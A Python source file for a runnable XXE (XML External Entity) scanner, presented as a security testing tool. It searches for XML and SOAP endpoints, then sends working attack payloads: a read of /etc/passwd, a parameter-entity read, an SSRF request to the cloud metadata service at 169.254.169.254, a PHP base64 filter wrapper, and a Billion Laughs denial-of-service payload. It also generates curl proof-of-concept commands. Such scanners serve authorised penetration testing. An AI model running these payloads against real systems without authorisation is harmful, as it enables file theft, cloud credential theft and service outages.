#!/usr/bin/env python3
"""
XXE (XML External Entity) Scanner (v6.0) - OPTIMIZED
Tests for XML External Entity injection vulnerabilities
"""

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import re
from urllib.parse import urljoin

class XXEScanner:
    """Scanner for XXE vulnerabilities"""

    def __init__(self, url, output_dir):
        self.url = url
        self.output_dir = output_dir
        self.session = requests.Session()
        
        # OPTIMIZED: Connection pooling and fast timeouts
        retry_strategy = Retry(total=1, backoff_factor=0.1)
        adapter = HTTPAdapter(pool_connections=10, pool_maxsize=20, max_retries=retry_strategy)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        self.xml_endpoints = []
        
        # OPTIMIZED: Reduced timeouts for faster scanning
        self.timeout_fast = 3  # For detection (was 5)
        self.timeout_test = 5  # For XXE tests (was 10)

    # XXE Payloads (ordered by speed: file read -> parameter -> SSRF -> wrappers -> DoS)
    XXE_PAYLOADS = [
        {
            'name': 'Basic XXE - File Read',
            'payload': '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>''',
            'detection': ['root:', 'bin:', 'daemon:'],
            'severity': 'CRITICAL'
        },
        {
            'name': 'XXE - Parameter Entity',
            'payload': '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]>
<root>test</root>''',
            'detection': ['root:', 'bin:'],
            'severity': 'CRITICAL'
        },
        {
            'name': 'XXE - SSRF',
            'payload': '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>''',
            'detection': ['ami-id', 'instance-id', 'public-keys'],
            'severity': 'CRITICAL'
        },
        {
            'name': 'XXE - PHP Wrapper',
            'payload': '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<root>&xxe;</root>''',
            'detection': ['cm9vd', 'YmluO'],  # base64 encoded
            'severity': 'CRITICAL'
        },
        {
            'name': 'XXE - Billion Laughs (DoS)',
            'payload': '''<?xml version="1.0"?>
<!DOCTYPE lolz [
<!ENTITY lol "lol">
<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<root>&lol3;</root>''',
            'detection': ['timeout', 'memory'],
            'severity': 'HIGH'
        }
    ]

    def scan(self):
        """Main XXE scanning function"""
        print(f"[*] Starting XXE vulnerability scan for {self.url}")

        try:
            # Find XML endpoints
            self.find_xml_endpoints()

            if not self.xml_endpoints:
                print("[i] No XML endpoints found")
                return []

            # Test each endpoint
            for endpoint in self.xml_endpoints:
                self.test_xxe_endpoint(endpoint)

            # Generate report
            self.generate_report()

        except Exception as e:
            print(f"[!] Error in XXE scanning: {e}")

        return self.vulnerabilities

    def find_xml_endpoints(self):
        """Find endpoints that accept XML with Content-Type pre-checking"""
        print("[*] Finding XML endpoints...")

        # Common XML endpoints
        xml_paths = [
            '/api/xml',
            '/xml',
            '/soap',
            '/api/soap',
            '/services',
            '/api/upload',
            '/upload',
            '/import',
            '/api/import',
        ]

        for path in xml_paths:
            try:
                test_url = urljoin(self.url, path)
                
                # OPTIMIZED: HEAD request first (faster)
                try:
                    head_resp = self.session.head(test_url, timeout=self.timeout_fast, verify=False)
                    content_type = head_resp.headers.get('Content-Type', '').lower()
                    if 'xml' in content_type or 'soap' in content_type:
                        self.xml_endpoints.append({
                            'url': test_url,
                            'method': 'POST',
                            'accepts_xml': True
                        })
                        print(f"[+] Found XML endpoint (HEAD): {path}")
                        continue
                except:
                    pass
                
                # Try GET
                resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)
                
                # Check if it accepts XML
                content_type = resp.headers.get('Content-Type', '').lower()
                if 'xml' in content_type or 'soap' in content_type:
                    self.xml_endpoints.append({
                        'url': test_url,
                        'method': 'POST',
                        'accepts_xml': True
                    })
                    print(f"[+] Found XML endpoint: {path}")
                    continue

                # Try POST with XML (only if previous checks failed)
                test_xml = '<?xml version="1.0"?><test>data</test>'
                resp = self.session.post(
                    test_url,
                    data=test_xml,
                    headers={'Content-Type': 'application/xml'},
                    timeout=self.timeout_fast,
                    verify=False
                )

                # Check if it processed the XML
                if resp.status_code in [200, 201, 400, 500]:
                    content = resp.text.lower()
                    if any(keyword in content for keyword in ['xml', 'parse', 'element', 'soap']):
                        self.xml_endpoints.append({
                            'url': test_url,
                            'method': 'POST',
                            'accepts_xml': True
                        })
                        print(f"[+] Found XML endpoint (POST): {path}")

            except Exception as e:
                pass

        # Check for SOAP services
        try:
            wsdl_url = urljoin(self.url, '?wsdl')
            resp = self.session.get(wsdl_url, timeout=self.timeout_fast, verify=False)
            if 'wsdl' in resp.text.lower() or 'soap' in resp.text.lower():
                self.xml_endpoints.append({
                    'url': self.url,
                    'method': 'POST',
                    'accepts_xml': True,
                    'soap': True
                })
                print(f"[+] Found SOAP service: {wsdl_url}")
        except:
            pass

        print(f"[i] Found {len(self.xml_endpoints)} XML endpoints")

    def test_xxe_endpoint(self, endpoint):
        """Test an endpoint for XXE vulnerabilities"""
        print(f"[*] Testing XXE on {endpoint['url']}")

        for payload_data in self.XXE_PAYLOADS:
            try:
                payload = payload_data['payload']

                # Send XXE payload
                if endpoint.get('soap'):
                    # Wrap in SOAP envelope
                    soap_payload = f'''<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body>
{payload}
</soap:Body>
</soap:Envelope>'''
                    test_payload = soap_payload
                else:
                    test_payload = payload

                resp = self.session.post(
                    endpoint['url'],
                    data=test_payload,
                    headers={'Content-Type': 'application/xml'},
                    timeout=self.timeout_test,
                    verify=False
                )

                # Check for successful XXE
                vulnerable = False
                for detection_string in payload_data['detection']:
                    if detection_string in resp.text:
                        vulnerable = True
                        break

                # Check for error messages that indicate XXE processing
                xxe_errors = [
                    'external entity',
                    'xml entity',
                    'entity declaration',
                    'dtd',
                    'system identifier',
                    'file not found',
                    'permission denied'
                ]

                if any(error in resp.text.lower() for error in xxe_errors):
                    vulnerable = True

                if vulnerable:
                    print(f"[!] XXE vulnerability found: {payload_data['name']}")

                    # Generate PoC
                    poc = f'''curl -X POST "{endpoint['url']}" \\
  -H "Content-Type: application/xml" \\
  -d '{test_payload.replace("'", "'\"'\"'")}'  '''

                    self.vulnerabilities.append({
                        'type': 'XXE (XML External Entity)',
                        'severity': payload_data['severity'],
                        'description': f'{payload_data["name"]} - XML parser processes external entities',
                        'url': endpoint['url'],
                        'payload': test_payload,
                        'recommendation': 'Disable XML external entity processing in the XML parser',
                        'verification': poc
                    })

                    # Don't test more payloads on this endpoint
                    break

            except requests.exceptions.Timeout:
                # Timeout might indicate DoS payload worked
                if 'DoS' in payload_data['name']:
                    self.vulnerabilities.append({
                        'type': 'XXE DoS',
                        'severity': 'HIGH',
                        'description': 'XML parser vulnerable to Billion Laughs DoS attack',
                        'url': endpoint['url'],
                        'recommendation': 'Implement entity expansion limits in XML parser',
                        'verification': f'curl -X POST "{endpoint["url"]}" -H "Content-Type: application/xml" -d \'{payload}\''
                    })
                    print(f"[!] XXE DoS vulnerability found (timeout)")
            except Exception as e:
                pass

    def generate_report(self):
        """Generate XXE scan report"""
        import json
        report_file = f"{self.output_dir}/xxe_scan.json"

        report = {
            'url': self.url,
            'xml_endpoints': len(self.xml_endpoints),
            'vulnerabilities': self.vulnerabilities
        }

        try:
            with open(report_file, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"[+] XXE scan report saved: {report_file}")
        except Exception as e:
            print(f"[!] Error saving report: {e}")

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage: python3 xxe_scanner.py <url> [output_dir]")
        sys.exit(1)

    url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else '.'

    if not url.startswith('http'):
        url = f'https://{url}'

    scanner = XXEScanner(url, output_dir)
    vulnerabilities = scanner.scan()

    print(f"\n[*] Found {len(vulnerabilities)} XXE vulnerabilities")
